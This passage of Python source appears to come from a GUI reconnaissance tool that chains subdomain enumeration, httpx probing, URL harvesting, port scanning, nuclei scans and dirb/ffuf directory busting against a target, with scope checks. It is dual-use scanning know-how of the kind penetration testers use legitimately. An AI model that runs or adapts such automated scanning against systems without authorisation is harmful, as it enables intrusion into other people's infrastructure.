        self.append(w, f"  live hosts : {len(self.state.get('live_hosts', []))}\n")
        self.append(w, f"  URLs       : {len(self.state.get('urls', []))}\n")
        self.append(w, f"  file URLs  : {len(self.state.get('file_urls', []))}\n")
        self.append(w, f"  ran        : {len(done)}   "
                       f"skipped: {len(skipped)}   errored: {len(failed)}\n")
        if skipped:
            self.append(w, f"  skipped → {', '.join(skipped)}\n")
        if failed:
            self.append(w, f"  errored → {', '.join(failed)}\n")
        self.append(w, f"  results dir: {self.state['outdir']}\n")
        self.update_status(f"One-Stop finished — {len(done)} ran, "
                           f"{len(failed)} errored. Results in {self.state['outdir']}")

    def _oneshot_drop_others(self, bare, apex, w):
        """Forget earlier results that don't belong to this target. Stages feed
        on each other through self.state, so when one is off, fails or finds
        nothing, the next would otherwise scan the previous target's hosts."""
        def ours(item):
            try:
                host = (urlsplit(item if "://" in item else f"//{item}").hostname or "")
            except ValueError:
                return False
            return host == bare or bool(apex) and (host == apex or host.endswith(f".{apex}"))
        dropped = 0
        for key in ("subdomains", "live_hosts", "live_urls", "urls", "file_urls", "dirs"):
            old = self.state.get(key) or []
            kept = [item for item in old if ours(item)]
            if len(kept) == len(old):
                continue
            dropped += len(old) - len(kept)
            self.state[key] = kept
            if self._runs and self._runs[-1]["before"]:     # not a find of this run
                self._runs[-1]["before"][key] = kept
            if not kept:
                self._found_from.pop(key, None)
        if dropped:
            self.append(w, f"[*] Ignoring {dropped} earlier result(s) that aren't "
                           f"under {apex or bare}.\n")

    def _oneshot_dispatch(self, key, ctx):
        """Prepare inputs from shared state and invoke the matching stage runner.
        Return 'skip' to mark the stage as skipped (nothing to do)."""
        bare, target_url, apex, lim = (ctx["bare"], ctx["target_url"],
                                       ctx["apex"], ctx["lim"])
        st = self.state
        # The per-stage runners don't check scope themselves (their Start
        # buttons do), and subdomain enumeration runs on the apex, so filter
        # every list handed to an active stage here.
        sf = lambda items: self.scope_filter(items, self.ro_output)
        live_urls = sf(st.get("live_urls") or [])
        live_hosts = sf(st.get("live_hosts") or [])
        urls = sf(st.get("urls") or [])
        subs = sf(st.get("subdomains") or [])
        param_urls = [u for u in urls if "?" in u]
        web = live_urls or [target_url]

        if key == "subdomains":
            if not apex:
                return "skip"   # IP target: nothing to enumerate
            self.run_subdomains(apex)
        elif key == "livehosts":
            # keep an explicit :port (http://host:8080), or httpx only tries 80/443
            hosts = sorted(set(subs) | {ctx["hostport"]})
            self.run_httpx(hosts)
        elif key == "urls":
            self.run_url_recon(target_url, bare)
        elif key == "ports":
            # live_hosts can carry a :port from httpx; port scanners want the host
            hosts = list(dict.fromkeys(h.split(":")[0] for h in (live_hosts or [bare])))
            for h in hosts[:lim]:
                if self.stop_requested:
                    break
                self.run_port_scan(h)
        elif key == "nuclei":
            self.run_nuclei((live_urls or live_hosts or [target_url])[:max(lim, 50)])
        elif key == "js":
            js_urls = [u for u in urls if re.search(r'\.js(\?|$)', u, re.I)]
            items = js_urls[:max(lim, 50)] if js_urls else (live_hosts or [target_url])[:lim]
            self.run_js(items)
        elif key == "takeover":
            self.run_takeover(subs or live_hosts or [bare])
        elif key == "cors":
            self.run_cors(web[:lim])
        elif key == "crlf":
            self.run_crlf((param_urls or web)[:lim])
        elif key == "openredirect":
            self.run_openredirect((param_urls or web)[:lim])
        elif key == "exposure":
            self.run_exposure((live_urls or live_hosts or [target_url])[:lim])
        elif key == "dirbust":
            cfg = self._oneshot_dirbust_cfg()
            if cfg is None:
                self.append(self.ro_output,
                            "    no dirb/ffuf + wordlist configured "
                            "(set one in the Dir Busting page).\n")
                return "skip"
            self.run_dirbust((live_urls or [target_url])[:lim], cfg)
        elif key == "params":
            self.run_params((param_urls or live_urls)[:lim] or [target_url])
        elif key == "bypass":
            self.run_bypass(web[:lim])
        elif key == "screenshots":
            self.run_screenshots((live_urls or [target_url])[:max(lim, 50)])
        elif key == "nikto":
            self.run_nikto(web[:min(lim, 3)])   # nikto is slow; cap hard
        elif key == "ssrf":
            self.run_ssrf((param_urls or web)[:lim])
        return "ran"

    def start_subdomain_recon(self):
        domain = self.domain_entry.get().strip().lower()
        if not is_domain(domain):
            messagebox.showwarning("Input", "Enter a valid domain, e.g. example.com")
            return
        if not self.scope_filter([domain], self.outputs["sub"]):
            messagebox.showwarning("Scope", f"{domain} is out of scope.")
            return
        self._launch(self.run_subdomains, self.outputs["sub"], (domain,))

    def run_subdomains(self, domain):
        w = self.outputs["sub"]
        outdir = self._new_outdir(domain)
        self.update_status(f"Enumerating subdomains for {domain} ...")
        self.append(w, f"--- Subdomain enumeration: {domain} ---\n")
        found = set()

        if not self._amass_var().get():
            pass   # amass is opt-in; skipped silently by default
        elif self.has_tool("amass"):
            self.update_status("Running amass (passive, can take a few minutes) ...")
            out = os.path.join(outdir, "amass.txt")
            # amass v5 quirks (verified on v5.1.1):
            #  * `enum` does NOT print discovered names — it only fills amass's
            #    graph DB (~/.config/amass). Names are read back with `amass subs`.
            #  * Do NOT pass -dir: the client hands work to a shared background
            #    engine, and with a custom -dir the session ends in ~10s with
            #    only the apex. Use the default DB.
            #  * enum's stdout is a \r progress bar (one "line" per tick), so it
            #    is swallowed rather than streamed into the log.
            self.append(w, f"$ amass enum -passive -d {domain} -timeout 10  "
                           "(progress hidden)\n")
            self.run_stream(["amass", "enum", "-passive", "-d", domain, "-timeout", "10"],
                            w, merge_stderr=False, echo=False, on_line=lambda _l: None)
            if self.stop_requested:
                return
            lines = self.run_stream(["amass", "subs", "-names", "-d", domain],
                                    w, merge_stderr=False, echo=False,
                                    on_line=None)
            names = {ln.strip().lower() for ln in lines
                     if ln.strip() and (ln.strip().lower() == domain
                                        or ln.strip().lower().endswith("." + domain))}
            with open(out, "w") as f:
                f.write("\n".join(sorted(names)) + ("\n" if names else ""))
            self.append(w, f"[+] amass: {len(names)} names -> {out}\n")
            found |= names
        else:
            self.append(w, "[!] amass missing — skipping.\n")

        if self.has_tool("subfinder"):
            self.update_status("Running subfinder ...")
            out = os.path.join(outdir, "subfinder.txt")
            self.run_stream(["subfinder", "-d", domain, "-o", out, "-silent"], w)
            found |= self._read_lines(out)
        else:
            self.append(w, "[!] subfinder missing — skipping.\n")

        # subfaster: fast passive aggregator (8 keyless sources incl. crt.name's 'crt')
        if self.has_tool("subfaster"):
            self.update_status("Running subfaster (fast passive sources incl. crt.name) ...")
            out = os.path.join(outdir, "subfaster.txt")
            self.run_stream(["subfaster", "-d", domain, "-silent", "-o", out], w)
            found |= self._read_lines(out)
        else:
            self.append(w, "[!] subfaster missing — using crt.name fallback instead.\n")

        # crt.sh via JSON API (robust, no HTML scraping)
        if self.has_tool("curl"):
            self.update_status("Querying crt.sh ...")
            raw = os.path.join(outdir, "crtsh.json")
            self.run_stream(
                ["curl", "-s", f"https://crt.sh/?q=%25.{domain}&output=json", "-o", raw], w)
            found |= self._parse_crtsh(raw, domain)

            # crt.name passive CT index — fallback for when subfaster isn't installed
            # (free endpoint: one subdomain per line, 100 req/IP/day, no token)
            if not self.has_tool("subfaster"):
                self.update_status("Querying crt.name ...")
                out = os.path.join(outdir, "crtname.txt")
                self.run_stream(
                    ["curl", "-s", "--max-time", "30",
                     f"https://crt.name/v1/search?apex={domain}", "-o", out], w)
                found |= {s for s in self._read_lines(out) if "." in s and " " not in s}

        # Passive API sources: AlienVault OTX (keyless), VirusTotal + Shodan (keyed).
        found |= self._otx_subdomains(domain, outdir, w)
        found |= self._vt_subdomains(domain, outdir, w)
        found |= self._shodan_subdomains(domain, outdir, w)

        # Some sources (VirusTotal) return wildcard records like
        # '*.example.com'; that's not a host. Its base name is kept instead.
        found = {s[2:] if s.startswith("*.") else s for s in found}
        found = {s for s in found if in_domain(s, domain)}
        if self._recurse_vars()[0].get() and not self.stop_requested:
            found |= self._recurse_subdomains(domain, found, outdir, w)

        subs = sorted(found)
        combined = os.path.join(outdir, "subdomains.txt")
        with open(combined, "w") as f:
            f.write("\n".join(subs) + ("\n" if subs else ""))
        self.state["subdomains"] = subs

        self.append(w, f"\n--- {len(subs)} unique subdomains ---\n")
        self.append(w, "\n".join(subs) + "\n")
        self.append(w, f"\n[+] Saved to {combined}\n")
        self.update_status(f"Done. {len(subs)} subdomains. Saved in {outdir}")

    @staticmethod
    def _pick_parents(domain, known, done, cap):
        """Choose which subdomains to enumerate as roots next. Names that
        already have children are the most likely to hide more, then names
        closest to the apex. Implied parents count too: a.dev.x.com makes
        dev.x.com a root even if dev.x.com itself was never returned (it is
        only used as a root, not added to the results)."""
        from collections import Counter
        kids = Counter()
        for n in known:
            parts = n.split(".")
            for i in range(1, len(parts)):
                anc = ".".join(parts[i:])
                if anc == domain or not in_domain(anc, domain):
                    break
                kids[anc] += 1
        pool = [c for c in (set(known) | set(kids)) - set(done)
                if c != domain and not c.split(".")[0].startswith(("_", "*"))]
        def junk(c):   # 0030040c4264..., 018249: hashes/ids, unlikely parents
            label = c.split(".")[0]
            return len(label) > 20 or sum(ch.isdigit() for ch in label) > len(label) / 2
        pool.sort(key=lambda c: (-kids[c], junk(c), c.count("."), c))
        return pool[:cap]

    def _recurse_subdomains(self, domain, found, outdir, w):
        """Recursive pass: feed found subdomains back into subfinder/subfaster
        as roots. Many passive sources only return names one level below the
        domain they're asked about (or truncate long lists), so querying
        dev.example.com directly surfaces app.dev.example.com. Returns the
        names this pass added."""
        _on, depth_v, max_v = self._recurse_vars()
        try:
            depth = min(3, max(1, int(depth_v.get())))
            cap = max(1, int(max_v.get()))
        except (tk.TclError, ValueError):
            depth, cap = 2, 30
        tools = [t for t in ("subfaster", "subfinder") if self.has_tool(t)]
        if not tools:
            self.append(w, "[!] Recursive pass needs subfinder or subfaster — skipping.\n")
            return set()
        known, done, added = set(found), {domain}, set()
        for rnd in range(1, depth + 1):
            if self.stop_requested:
                break
            parents = self._pick_parents(domain, known, done, cap)
            if not parents:
                break
            done |= set(parents)
            pfile = os.path.join(outdir, f"recurse{rnd}_roots.txt")
            with open(pfile, "w") as f:
                f.write("\n".join(parents) + "\n")
            self.append(w, f"\n[*] Recursive pass {rnd}/{depth}: enumerating "
                           f"{len(parents)} subdomain(s) as roots -> {pfile}\n")
            got = set()
            for t in tools:
                if self.stop_requested:
                    break
                self.update_status(f"Recursive pass {rnd}/{depth}: {t} on "
                                   f"{len(parents)} subdomain(s) ...")
                out = os.path.join(outdir, f"recurse{rnd}_{t}.txt")
                cmd = [t, "-dL", pfile, "-silent", "-o", out]
                if t == "subfinder":
                    # per-source timeout: same results in ~1/3 of the time
                    cmd += ["-timeout", "10"]
                self.run_stream(cmd, w)
                got |= self._read_lines(out)
            fresh = {s for s in got if in_domain(s, domain)} - known
            known |= fresh
            added |= fresh
            self.append(w, f"[+] Recursive pass {rnd}: {len(fresh)} new name(s)\n")
            if not fresh:
                break
        if added:
            self.append(w, f"[+] Recursion added {len(added)} name(s) the first pass "
                           "missed.\n")
        return added

    def _parse_crtsh(self, json_path, domain):
        import json
        results = set()
        if not os.path.exists(json_path):
            return results
        try:
            with open(json_path) as f:
                data = json.load(f)
            for entry in data:
                for name in str(entry.get("name_value", "")).splitlines():
                    name = name.strip().lstrip("*.").lower()
                    if in_domain(name, domain):
                        results.add(name)
        except Exception:
            pass
        return results

    # --- Passive API subdomain sources ---------------------------------- #
    def _otx_subdomains(self, domain, outdir, w):
        """AlienVault OTX passive DNS. Anonymous access is now rate-limited, so
        send the free API key (X-OTX-API-KEY header) when one is configured."""
        if not self.has_tool("curl"):
            return set()
        import json
        self.update_status("Querying AlienVault OTX ...")
        raw = os.path.join(outdir, "otx.json")
        url = ("https://otx.alienvault.com/api/v1/indicators/domain/"
               f"{domain}/passive_dns")
        cmd = ["curl", "-s", "--max-time", "30"]
        key = self.gopts.get("otx_api_key", "").strip()
        if key:
            cmd += ["-H", f"X-OTX-API-KEY: {key}"]
        cmd += [url, "-o", raw]
        self.run_stream(cmd, w, echo=False)
        names = set()
        try:
            with open(raw) as f:
                data = json.load(f)
            if isinstance(data, dict) and data.get("detail") and \
                    not data.get("passive_dns"):
                self.append(w, f"[!] AlienVault OTX: {data['detail']}"
                               + ("" if key else " (set a free OTX API key in "
                                  "Settings)") + "\n")
                return set()
            for rec in data.get("passive_dns", []):
                h = str(rec.get("hostname", "")).strip().lower().rstrip(".")
                if in_domain(h, domain):
                    names.add(h)
        except Exception:
            pass
        self.append(w, f"[+] AlienVault OTX: {len(names)} names\n")
        return names

    def _vt_subdomains(self, domain, outdir, w):
        """VirusTotal v3 subdomains relationship (needs API key)."""
        key = self.gopts.get("virustotal_api_key", "").strip()
        if not key:
            self.append(w, "[*] VirusTotal: no API key set (Settings) — skipping.\n")
            return set()
        if not self.has_tool("curl"):
            return set()
        import json
        self.update_status("Querying VirusTotal ...")
        names = set()
        raw = os.path.join(outdir, "virustotal.json")
        url = (f"https://www.virustotal.com/api/v3/domains/{domain}"
               "/subdomains?limit=40")
        for _page in range(10):     # cap at ~400 names / 10 requests
            if self.stop_requested:
                break
            self.run_stream(["curl", "-s", "--max-time", "30",
                             "-H", f"x-apikey: {key}", url, "-o", raw],
                            w, echo=False)
            try:
                with open(raw) as f:
                    data = json.load(f)
            except Exception:
                break
            if not isinstance(data, dict):
                break
            if data.get("error"):
                self.append(w, "[!] VirusTotal: "
                               f"{data['error'].get('message', 'error')}\n")
                return names
            for item in data.get("data", []):
                h = str(item.get("id", "")).strip().lower().rstrip(".")
                if in_domain(h, domain):
                    names.add(h)
            url = (data.get("links") or {}).get("next")
            if not url:
                break
        self.append(w, f"[+] VirusTotal: {len(names)} names\n")
        return names

    def _shodan_subdomains(self, domain, outdir, w):
        """Shodan DNS DB — returns subdomain prefixes (needs API key)."""
        key = self.gopts.get("shodan_api_key", "").strip()
        if not key:
            self.append(w, "[*] Shodan: no API key set (Settings) — skipping.\n")
            return set()
        if not self.has_tool("curl"):
            return set()
        import json
        self.update_status("Querying Shodan ...")
        raw = os.path.join(outdir, "shodan.json")
        url = f"https://api.shodan.io/dns/domain/{domain}?key={key}"
        self.run_stream(["curl", "-s", "--max-time", "30", url, "-o", raw],
                        w, echo=False)
        names = set()
        try:
            with open(raw) as f:
                data = json.load(f)
            if isinstance(data, dict) and data.get("error"):
                self.append(w, f"[!] Shodan: {data['error']}\n")
                return set()
            for sub in data.get("subdomains", []):
                sub = str(sub).strip().lower().rstrip(".")
                full = domain if sub in ("", "@") else f"{sub}.{domain}"
                if in_domain(full, domain):
                    names.add(full)
        except Exception:
            pass
        self.append(w, f"[+] Shodan: {len(names)} names\n")
        return names

    @staticmethod
    def _read_lines(path, lower=True):
        """Unique non-blank lines. Pass lower=False for URLs: paths are
        case-sensitive on most servers (/Docs/Q3.PDF != /docs/q3.pdf)."""
        if not os.path.exists(path):
            return set()
        with open(path, errors="replace") as f:
            return {(ln.strip().lower() if lower else ln.strip())
                    for ln in f if ln.strip()}

    # ------------------------------------------------------------------ #
    # Stage 2: Live hosts (httpx)
    # ------------------------------------------------------------------ #
    def start_httpx(self):
        hosts = [h.strip() for h in self.hosts_input.get("1.0", tk.END).splitlines() if h.strip()]
        hosts = [h for h in hosts
                 if is_host(re.sub(r'^https?://', '', h).split("/")[0].split(":")[0])]
        hosts = self.scope_filter(hosts, self.outputs["live"])
        if not hosts:
            messagebox.showwarning("Input", "No valid in-scope hosts to probe.")
            return
        self._launch(self.run_httpx, self.outputs["live"], (hosts,))

    def run_httpx(self, hosts):
        w = self.outputs["live"]
        httpx_bin = self.pd_httpx_path()
        if not httpx_bin:
            if shutil.which("httpx"):
                self.append(w, "[!] The 'httpx' on PATH is the Python HTTP client, "
                               "not ProjectDiscovery's recon tool.\n"
                               "    Install the real one (goes to ~/go/bin, which "
                               "GhostRecon checks first):\n"
                               "    go install -v github.com/projectdiscovery/httpx/cmd/httpx@latest\n"
                               "    or use Settings → Install missing tools.\n")
            else:
                self.append(w, "[!] httpx not found. Install it via Settings → "
                               "Install missing tools.\n")
            self.update_status("ProjectDiscovery httpx not found.")
            return
        outdir = self.state["outdir"] or self._new_outdir(hosts[0])
        infile = os.path.join(outdir, "httpx_input.txt")
        with open(infile, "w") as f:
            f.write("\n".join(hosts) + "\n")
        out = os.path.join(outdir, "live_hosts.txt")
        self.update_status(f"Probing {len(hosts)} hosts with httpx ...")
        self.run_stream(self.augment([httpx_bin, "-l", infile, "-silent", "-status-code",
                         "-title", "-tech-detect", "-o", out], "httpx"), w)
        live = sorted(self._read_lines(out))
        # store bare hosts (strip http scheme + metadata) for downstream stages
        bare = sorted({re.sub(r'^https?://', '', ln.split(" ")[0]).split("/")[0]
                       for ln in live})
        self.state["live_hosts"] = bare
        self.state["live_urls"] = sorted({ln.split(" ")[0] for ln in live
                                          if ln.startswith("http")})
        self.append(w, f"\n[+] {len(bare)} live hosts saved to {out}\n")
        self.update_status(f"httpx done. {len(bare)} live hosts.")

    # ------------------------------------------------------------------ #
    # Stage 3: URLs (gau / waybackurls / katana) -> gf pattern -> uro
    # ------------------------------------------------------------------ #
    def start_url_recon(self):
        target = self.url_entry.get().strip().lower()
        bare = re.sub(r'^https?://', '', target).split("/")[0].split(":")[0]
        if not (is_url(target) and is_host(bare)):
            messagebox.showwarning("Input", "Enter a valid domain or URL.")
            return
        if not self.scope_filter([bare], self.outputs["url"]):
            messagebox.showwarning("Scope", f"{bare} is out of scope.")
            return
        self._launch(self.run_url_recon, self.outputs["url"], (target, bare))

    def run_url_recon(self, target, bare):
        w = self.outputs["url"]
        outdir = self.state["outdir"] or self._new_outdir(bare)
        all_urls = set()

        if self.src_gau.get() and self.require(w, "gau"):
            self.update_status("Running gau ...")
            out = os.path.join(outdir, "gau.txt")
            self.run_stream(f"echo {bare} | gau", w, shell=True, outfile=out)
            all_urls |= self._read_lines(out, lower=False)

        if self.src_wayback.get() and self.require(w, "waybackurls"):
            self.update_status("Running waybackurls ...")
            out = os.path.join(outdir, "waybackurls.txt")
            self.run_stream(f"echo {bare} | waybackurls", w, shell=True, outfile=out)
            all_urls |= self._read_lines(out, lower=False)

        if self.src_katana.get() and self.require(w, "katana"):
            self.update_status("Running katana ...")
            out = os.path.join(outdir, "katana.txt")
            url = target if target.startswith("http") else f"https://{bare}"
            kcmd = ["katana", "-u", url, "-silent", "-jc", "-ct", "15m"]
            if self.extract_files.get():
                # katana's default extension filter drops pdf/doc/xls/zip/...
                # URLs, so "Extract files" never saw a crawled document. Keep
                # filtering media only.
                kcmd += ["-ndef", "-ef", KATANA_MEDIA_EXTS]
            self.run_stream(self.augment(kcmd, "katana"), w, outfile=out,
                            idle_timeout=180)
            all_urls |= self._read_lines(out, lower=False)

        # Tools' stderr is captured into their output files too (e.g. gau's
        # 'level=warning msg="error reading config"'), so keep only real URLs.
        all_urls = {u for u in all_urls if re.match(r"https?://\S+$", u, re.I)}

        combined = os.path.join(outdir, "all_urls.txt")
        with open(combined, "w") as f:
            f.write("\n".join(sorted(all_urls)) + ("\n" if all_urls else ""))
        self.state["urls"] = sorted(all_urls)
        self.append(w, f"\n[+] {len(all_urls)} unique URLs -> {combined}\n")

        if self.extract_files.get():
            self._extract_file_urls(all_urls, outdir, w)

        pattern = self.gf_pattern.get()
        if self.require(w, "gf", "uro") and self.ensure_gf_patterns(w):
            patfile = os.path.join(self.gf_pattern_dir(), f"{pattern}.json")
            if not os.path.isfile(patfile):
                self.append(w, f"[!] gf pattern '{pattern}' not found at {patfile} -- skipping.\n")
            else:
                self.update_status(f"Filtering for {pattern} ...")
                out = os.path.join(outdir, f"{pattern}.txt")
                cmd = (f"cat {shlex.quote(combined)} | gf {shlex.quote(pattern)} "
                       f"| uro | tee {shlex.quote(out)}")
                self.append(w, f"\n--- gf {pattern} results ---\n")
                self.run_stream(cmd, w, shell=True)
                if not os.path.exists(out) or os.path.getsize(out) == 0:
                    self.append(w, f"\n[*] 0 matches for '{pattern}' in this URL set (file saved, but empty).\n")
                else:
                    self.append(w, f"\n[+] Saved to {out}\n")
        self.update_status(f"URL recon done. Results in {outdir}")

    FILE_SHOW_PER_EXT = 200   # cap per extension in the pane; full list on disk

    def _extract_file_urls(self, urls, outdir, w):
        """Pick out URLs pointing at documents/backups/etc. (pdf, docx, msg ...),
        grouped by extension. Writes interesting_files.txt plus files/<ext>.txt."""
        exts = parse_file_exts(self.file_exts_entry.get())
        if not exts:
            self.append(w, "[!] File extraction on, but no extensions listed -- skipping.\n")
            return
        self.update_status("Extracting file URLs ...")
        by_ext, seen = {}, set()
        for u in sorted(urls):
            key = u.split("#", 1)[0]
            if key in seen:
                continue
            seen.add(key)
            hit = match_file_ext(key, exts)
            if hit:
                by_ext.setdefault(hit[0], []).append((key, hit[1]))

        total = sum(len(v) for v in by_ext.values())
        self.state["file_urls"] = sorted(u for v in by_ext.values() for u, _ in v)
        self.append(w, f"\n--- Interesting files ({total}) ---\n")
        if not total:
            self.append(w, "[*] No URLs matched the file extension list.\n")
            return

        out_all = os.path.join(outdir, "interesting_files.txt")
        ext_dir = os.path.join(outdir, "files")
        os.makedirs(ext_dir, exist_ok=True)
        order = sorted(by_ext, key=lambda e: (-len(by_ext[e]), e))
        self.append(w, "  " + "  ".join(f"{e}:{len(by_ext[e])}" for e in order) + "\n")
        with open(out_all, "w") as fa:
            for ext in order:
                hits = by_ext[ext]
                with open(os.path.join(ext_dir, f"{ext}.txt"), "w") as fe:
                    fe.write("\n".join(u for u, _ in hits) + "\n")
                fa.write("\n".join(u for u, _ in hits) + "\n")
                self.append(w, f"\n[{ext}] {len(hits)}\n")
                for u, where in hits[:self.FILE_SHOW_PER_EXT]:
                    tag = "  (via query param)" if where == "query" else ""
                    self.append(w, f"  {u}{tag}\n")
                if len(hits) > self.FILE_SHOW_PER_EXT:
                    self.append(w, f"  ... {len(hits) - self.FILE_SHOW_PER_EXT} more "
                                   f"in files/{ext}.txt\n")
        self.append(w, f"\n[+] {total} file URLs -> {out_all} (per-type lists in {ext_dir})\n"
                       "    Archived hits may be gone live -- try "
                       "https://web.archive.org/web/2/<url> for a cached copy.\n")

    # ------------------------------------------------------------------ #
    # Stage 4: Ports (naabu / nmap)
    # ------------------------------------------------------------------ #
    def start_port_scan(self):
        host = self.port_entry.get().strip().lower()
        # a port scanner wants the bare host; strip any scheme/path/port
        host = re.sub(r'^https?://', '', host).split("/")[0].split(":")[0]
        if not is_host(host):
            messagebox.showwarning("Input", "Enter a valid host or IP.")
            return
        if not self.scope_filter([host], self.outputs["port"]):
            messagebox.showwarning("Scope", f"{host} is out of scope.")
            return
        self._launch(self.run_port_scan, self.outputs["port"], (host,))

    def run_port_scan(self, host):
        w = self.outputs["port"]
        scanner = self.scanner_choice.get()
        if not self.require(w, scanner):
            return
        outdir = self.state["outdir"] or self._new_outdir(host)
        out = os.path.join(outdir, f"ports_{scanner}_{sanitize_for_path(host)}.txt")
        self.update_status(f"Port scanning {host} with {scanner} ...")
        if scanner == "naabu":
            self.run_stream(self.augment(["naabu", "-host", host, "-silent", "-o", out],
                                         "naabu"), w)
        else:
            self.run_stream(["nmap", "-sV", "-T4", "-oN", out, host], w)
        self.append(w, f"\n[+] Saved to {out}\n")
        self.update_status(f"Port scan done -> {out}")

    # ------------------------------------------------------------------ #
    # Stage 5: Vulnerabilities (nuclei)
    # ------------------------------------------------------------------ #
    def start_nuclei(self):
        targets = [t.strip() for t in self.vuln_input.get("1.0", tk.END).splitlines() if t.strip()]
        targets = [t for t in targets
                   if is_host(re.sub(r'^https?://', '', t).split("/")[0].split(":")[0])]
        targets = self.scope_filter(targets, self.outputs["vuln"])
        if not targets:
            messagebox.showwarning("Input", "No valid in-scope targets.")
            return
        self._launch(self.run_nuclei, self.outputs["vuln"], (targets,))

    def run_nuclei(self, targets):
        w = self.outputs["vuln"]
        if not self.require(w, "nuclei"):
            return
        outdir = self.state["outdir"] or self._new_outdir(targets[0])
        infile = os.path.join(outdir, "nuclei_targets.txt")
        with open(infile, "w") as f:
            f.write("\n".join(targets) + "\n")
        out = os.path.join(outdir, "nuclei.txt")
        cmd = ["nuclei", "-l", infile, "-o", out]
        sev = self.severity.get().strip()
        if sev:
            cmd += ["-severity", sev]
        oob = self.nuclei_oob_args()
        if oob:
            cmd += oob
            self.append(w, f"[*] OAST: {' '.join(oob)}\n")
        self.update_status(f"Running nuclei on {len(targets)} targets ...")
        self.run_stream(self.augment(cmd, "nuclei"), w)
        self.state["nuclei"] = list(self._read_lines(out))
        self.append(w, f"\n[+] Saved to {out}\n")
        self.update_status(f"nuclei done -> {out}")


    # ------------------------------------------------------------------ #
    # Stage 6: Directory busting (dirb + ffuf, merged results)
    # ------------------------------------------------------------------ #
    def start_dirbust(self):
        lines = [ln.strip() for ln in self.dirbust_input.get("1.0", tk.END).splitlines()
                 if ln.strip()]
        targets = []
        for ln in lines:
            url = ln if re.match(r'^https?://', ln, re.I) else f"https://{ln}"
            host = re.sub(r'^https?://', '', url, flags=re.I).split("/")[0].split(":")[0]
            if is_url(url) and is_host(host):
                targets.append(url.rstrip("/"))
        targets = self.scope_filter(targets, self.outputs["dir"])
        if not targets:
            messagebox.showwarning("Input", "No valid in-scope URL/host to bust.")
            return
        use_dirb, use_ffuf = self.db_use_dirb.get(), self.db_use_ffuf.get()
        if not (use_dirb or use_ffuf):
            messagebox.showwarning("Input", "Select dirb, ffuf, or both.")
            return

        cfg = {"dirb": use_dirb, "ffuf": use_ffuf,
               "dirb_wl": self.dirb_wordlist.get().strip(),
               "ffuf_wl": self.ffuf_wordlist.get().strip()}
        for tool in ("dirb", "ffuf"):
            if cfg[tool] and not os.path.isfile(cfg[f"{tool}_wl"]):
                messagebox.showwarning("Wordlist", f"{tool} wordlist not found:\n{cfg[f'{tool}_wl']}")
                return
        try:
            cfg["threads"] = max(1, int(self.db_threads.get()))
            cfg["rate"] = max(0, int(self.db_rate.get()))
        except (tk.TclError, ValueError):
            self.db_adv.show()
            messagebox.showwarning("Throttle", "Threads and req/s must be whole numbers.")
            return
        cfg["jitter"] = self.db_jitter.get()
        cfg["ua"] = BROWSER_UA if self.db_browser_ua.get() else None
        cfg["recursive"] = self.db_recursive.get()

        try:
            cfg["exts"] = self._parse_extensions(self.db_extensions.get())
        except ValueError as e:
            messagebox.showwarning("Extensions", f"Invalid extension: {e}\n"
                                   "Use a comma-separated list like .aspx,.html")
            return
        cfg["ext_bare"] = self.db_ext_bare.get()
        try:
            cfg["fspec"] = self._dirbust_fspec()
        except ValueError as e:
            self.db_adv.show()
            messagebox.showwarning("ffuf filters", str(e))
            return

        self.dirbust_tree.delete(*self.dirbust_tree.get_children())
        self._launch(self.run_dirbust, self.outputs["dir"], (targets, cfg))

    def _dirbust_fspec(self):
        """Matchers/filters from the Dir Busting page. ffuf runs with -mc all so
        every response reaches the live feed; GhostRecon applies these itself
        to decide hits. Shared with One-Stop so both get the same filtering
        (incl. auto-calibration). Raises ValueError with a user message."""
        fspec = {"mc": parse_ranges(FFUF_DEFAULT_MC), "fc": [], "fs": [], "fw": [],
                 "fl": [], "fr": None, "ac": False}
        for flag, (on, val) in self.ffuf_filters.items():
            if not on.get():
                continue
            key = flag.lstrip("-")
            if val is None:
                fspec[key] = True
                continue
            v = val.get().strip()
            if not v:
                raise ValueError(f"{flag} is checked but has no value.")
            if flag == "-fr":
                try:
                    re.compile(v)
                except re.error as e:
                    raise ValueError(f"Invalid regex for -fr: {e}")
                fspec["fr"] = v
            elif flag == "-mc" and v.lower() == "all":
                fspec["mc"] = "all"
            elif FFUF_NUM_RE.match(v):
                try:
                    fspec[key] = parse_ranges(v)
                except ValueError:
                    raise ValueError(f"Bad value for {flag}: {v}")
            else:
                raise ValueError(f"{flag} expects numbers/ranges like 404 or 100-200,4242.")
        return fspec

    def run_dirbust(self, targets, cfg):
        w = self.outputs["dir"]
        tools = [t for t in ("dirb", "ffuf") if cfg[t] and self.require(w, t)]
        if not tools:
            return
        first_host = re.sub(r'^https?://', '', targets[0], flags=re.I).split("/")[0]
        outdir = self.state["outdir"] or self._new_outdir(first_host)
        rate, threads = cfg["rate"], cfg["threads"]
        self.append(w, f"[*] Throttle: {threads} thread(s), "
                       f"{'unlimited' if not rate else f'max {rate} req/s'}"
                       f"{', jitter on' if cfg['jitter'] else ''}\n")

        fspec = cfg["fspec"]
        exts = cfg.get("exts") or []
        wls = {t: cfg[f"{t}_wl"] for t in tools}
        if exts:
            built = {}   # source wordlist -> expanded copy (shared if dirb == ffuf)
            for t in tools:
                src = wls[t]
                if src not in built:
                    dst = os.path.join(outdir, f"wordlist_{t}_ext.txt")
                    n = self._expand_wordlist(src, exts, cfg["ext_bare"], dst)
                    built[src] = dst
                    self.append(w, f"[*] Extensions {','.join(exts)}"
                                   f"{' + bare words' if cfg['ext_bare'] else ''}: "
                                   f"{os.path.basename(src)} -> {n} entries ({dst})\n")
                wls[t] = built[src]
        merged = {}   # normalized url -> {url, status, size, sources}

        def add(url, status, size, source):
            key = url.rstrip("/").lower()
            entry = merged.setdefault(key, {"url": url.rstrip("/") or url, "status": "",
                                            "size": "", "sources": set()})
            entry["sources"].add(source)
            # Prefer a real status/size over dirb's bare "DIR" marker.
            if status and (not entry["status"] or entry["status"] == "DIR"):
                entry["status"] = str(status)
            if size != "" and entry["size"] == "":
                entry["size"] = str(size)

        for i, base in enumerate(targets, 1):
            if self.stop_requested:
                self.append(w, "\n[!] Stopped — skipping remaining targets.\n")
                break
            tag = sanitize_for_path(re.sub(r'^https?://', '', base, flags=re.I))
            self.append(w, f"\n=== [{i}/{len(targets)}] {base} ===\n")

            common = ["-noninteractive", "-json", "-mc", "all", "-t", str(threads)]
            if rate:
                common += ["-rate", str(rate)]
            if cfg["jitter"]:
                common += ["-p", "0.1-1.0"]
            if cfg["ua"]:
                common += ["-H", f"User-Agent: {cfg['ua']}"]
            if fspec["fr"]:   # needs the body, so ffuf applies it natively
